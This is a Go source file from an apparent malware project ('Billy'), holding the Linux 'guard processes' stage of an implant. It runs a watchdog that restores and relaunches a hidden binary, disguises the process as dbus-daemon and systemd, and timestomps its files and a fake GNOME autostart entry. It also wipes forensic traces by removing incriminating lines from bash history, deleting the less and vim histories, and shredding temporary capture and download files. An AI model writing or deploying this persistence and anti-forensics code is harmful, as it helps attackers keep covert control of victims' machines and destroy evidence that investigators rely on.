//go:build linux
// +build linux

package guardprocesses

import (
	"Billy/pkg/constants"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

type linuxGuardProcesses struct{}

func newGuardProcesses() GuardProcesses {
	return &linuxGuardProcesses{}
}

func (g *linuxGuardProcesses) BackgroundTasks() {
	fmt.Println("[*] Stage 7: Launching background tasks")

	go g.goroutine1_Watchdog()

	go g.goroutine4_ProcessCamouflage()

	go g.goroutine5_AntiForensics()

	fmt.Println("[+] All background tasks running")
}

func (g *linuxGuardProcesses) goroutine1_Watchdog() {
	for {
		time.Sleep(30 * time.Second)

		if _, err := os.Stat(constants.HiddenPath_Linux); os.IsNotExist(err) {
			fmt.Println("[!] Watchdog: Binary missing, restoring...")
			restoreBinary()
		}

		pidFile := filepath.Join(constants.PersistenceDir_Linux, ".pid")
		if pidData, err := os.ReadFile(pidFile); err == nil {
			pid := strings.TrimSpace(string(pidData))
			if pid != "" {
				if _, err := os.Stat(fmt.Sprintf("/proc/%s", pid)); err == nil {
					continue
				}
			}
		}

		cmd := exec.Command(constants.HiddenPath_Linux)
		cmd.Start()

		os.WriteFile(pidFile, []byte(fmt.Sprintf("%d", cmd.Process.Pid)), 0644)
	}
}
func restoreBinary() {
	selfExe, _ := os.Readlink("/proc/self/exe")
	if selfExe == "" {
		return
	}

	selfData, err := os.ReadFile(selfExe)
	if err != nil {
		return
	}

	os.MkdirAll(constants.PersistenceDir_Linux, 0700)
	os.WriteFile(constants.HiddenPath_Linux, selfData, 0755)
	exec.Command("touch", "-r", "/bin/ls", constants.HiddenPath_Linux).Run()
}

func (g *linuxGuardProcesses) goroutine4_ProcessCamouflage() {
	for {
		time.Sleep(5 * time.Minute)

		disguiseProcess()

		if isProcessCamouflaged() {
			continue
		}

		args := []string{
			"/usr/lib/dbus-daemon",
			"--system",
			"--fork",
		}
		cmd := exec.Command(constants.HiddenPath_Linux, args...)
		cmd.Env = append(os.Environ(), "ARGV0=/usr/lib/dbus-daemon")
		cmd.Start()

	}
}

func isProcessCamouflaged() bool {
	cmdline, _ := os.ReadFile("/proc/self/cmdline")
	return strings.Contains(string(cmdline), "dbus-daemon")
}

func disguiseProcess() {
	cmd := exec.Command("sleep", "infinity")
	cmd.Start()

	os.Setenv("_", "/usr/lib/systemd/systemd")
}

func (g *linuxGuardProcesses) goroutine5_AntiForensics() {
	for {
		time.Sleep(15 * time.Minute)

		cleanUserLogs()

		cleanTemporaryFiles()

		randomizeTimestamps()
	}
}

func cleanUserLogs() {
	bashHistory := filepath.Join(os.Getenv("HOME"), ".bash_history")

	// Проверяем, не открыт ли файл
	if isFileOpen(bashHistory) {
		return
	}

	if data, err := os.ReadFile(bashHistory); err == nil {
		lines := strings.Split(string(data), "\n")
		var cleanLines []string

		suspiciousPatterns := []string{
			"chmod", "crack", "hack", "exploit", "./cracked",
			constants.PersistenceName_Linux, constants.HiddenPath_Linux,
		}

		for _, line := range lines {
			isSuspicious := false
			for _, pattern := range suspiciousPatterns {
				if strings.Contains(strings.ToLower(line), pattern) {
					isSuspicious = true
					break
				}
			}
			if !isSuspicious {
				cleanLines = append(cleanLines, line)
			}
		}

		os.WriteFile(bashHistory, []byte(strings.Join(cleanLines, "\n")), 0600)
	}

	lessHist := filepath.Join(os.Getenv("HOME"), ".lesshst")
	os.Remove(lessHist)

	vimInfo := filepath.Join(os.Getenv("HOME"), ".viminfo")
	if data, err := os.ReadFile(vimInfo); err == nil {

		lines := strings.Split(string(data), "\n")
		var cleanLines []string
		for _, line := range lines {
			if !strings.Contains(line, constants.PersistenceName_Linux) &&
				!strings.Contains(line, ".cache/.dbus") {
				cleanLines = append(cleanLines, line)
			}
		}
		os.WriteFile(vimInfo, []byte(strings.Join(cleanLines, "\n")), 0600)
	}
}

func isFileOpen(path string) bool {
	cmd := exec.Command("lsof", path)
	return cmd.Run() == nil
}

func cleanTemporaryFiles() {

	tmpPatterns := []string{
		"/tmp/.sysinfo*",
		"/tmp/.screen_*",
		"/tmp/.download_*",
	}

	for _, pattern := range tmpPatterns {
		files, err := filepath.Glob(pattern)
		if err == nil {
			for _, f := range files {
				exec.Command("shred", "-u", f).Run()
				os.Remove(f)
			}
		}
	}
}

func randomizeTimestamps() {
	now := time.Now()

	randomTime := now.Add(-time.Duration(time.Now().UnixNano()%86400) * time.Second)
	timeStr := randomTime.Format("200601021504.05")

	exec.Command("touch", "-t", timeStr, constants.HiddenPath_Linux).Run()

	autostartFile := filepath.Join(os.Getenv("HOME"), ".config", "autostart",
		"gnome-settings-daemon.desktop")
	exec.Command("touch", "-t", timeStr, autostartFile).Run()
}
